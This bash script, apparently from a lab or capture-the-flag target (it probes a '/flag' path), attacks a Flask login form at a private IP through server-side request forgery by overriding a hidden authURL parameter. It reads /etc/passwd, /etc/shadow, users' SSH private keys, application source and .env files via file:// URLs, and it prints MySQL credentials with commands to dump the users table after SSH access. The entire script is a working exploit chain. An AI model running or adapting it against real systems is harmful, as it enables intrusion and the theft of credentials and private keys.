#!/bin/bash
TARGET="192.168.71.117"

echo "=========================================="
echo "  PHASE 3A — SSRF via POST (authURL → 8081)"
echo "=========================================="

# The login form POSTs to /login with hidden authURL=http://127.0.0.1:8081
# We override authURL to different targets

echo "[*] SSRF POST → http://127.0.0.1:8081/"
curl -s -X POST "http://$TARGET:5000/login" \
  -d "username=admin&password=admin&authURL=http://127.0.0.1:8081/"

echo ""
echo "---"
echo "[*] SSRF POST → http://127.0.0.1:8081/etc/passwd"
curl -s -X POST "http://$TARGET:5000/login" \
  -d "username=admin&password=admin&authURL=http://127.0.0.1:8081/etc/passwd"

echo ""
echo "---"
echo "[*] SSRF POST → file:///etc/passwd"
curl -s -X POST "http://$TARGET:5000/login" \
  -d "username=admin&password=admin&authURL=file:///etc/passwd"

echo ""
echo "---"
echo "[*] SSRF POST → file:///etc/shadow"
curl -s -X POST "http://$TARGET:5000/login" \
  -d "username=admin&password=admin&authURL=file:///etc/shadow"

echo ""
echo "---"
echo "[*] SSRF POST → internal 8081 various paths"
for path in / /index.html /login /admin /config /api /status /credentials /flag; do
  echo ""
  echo "--- http://127.0.0.1:8081$path ---"
  curl -s -X POST "http://$TARGET:5000/login" \
    -d "username=admin&password=admin&authURL=http://127.0.0.1:8081$path"
done

echo ""
echo "---"
echo "[*] SSRF POST → read SSH keys for users"
for user in james auth ava ubuntu; do
  echo ""
  echo "--- file:///home/$user/.ssh/id_rsa ---"
  curl -s -X POST "http://$TARGET:5000/login" \
    -d "username=admin&password=admin&authURL=file:///home/$user/.ssh/id_rsa"
done

echo ""
echo "---"
echo "[*] SSRF POST → read flask app source"
for f in /opt/app/app.py /opt/app/.env /home/auth/app.py /home/auth/.env /var/lib/caddy/app.py /etc/caddy/Caddyfile; do
  echo ""
  echo "--- file://$f ---"
  curl -s -X POST "http://$TARGET:5000/login" \
    -d "username=admin&password=admin&authURL=file://$f"
done

echo ""
echo "=========================================="
echo "  PHASE 3B — MySQL via LFI (port 80)"
echo "  DB: productionDBUser / productionDBPassword0!"
echo "  NOTE: Run this section AFTER you get SSH access"
echo "=========================================="
echo ""
echo "[!] You cannot run MySQL from outside."
echo "[!] Get SSH first, then run:"
echo ""
echo "  mysql -u productionDBUser -p'productionDBPassword0!' -h 127.0.0.1 production -e 'SHOW TABLES;'"
echo "  mysql -u productionDBUser -p'productionDBPassword0!' -h 127.0.0.1 production -e 'SELECT * FROM users;'"
echo ""
echo "[*] Phase 3 done."
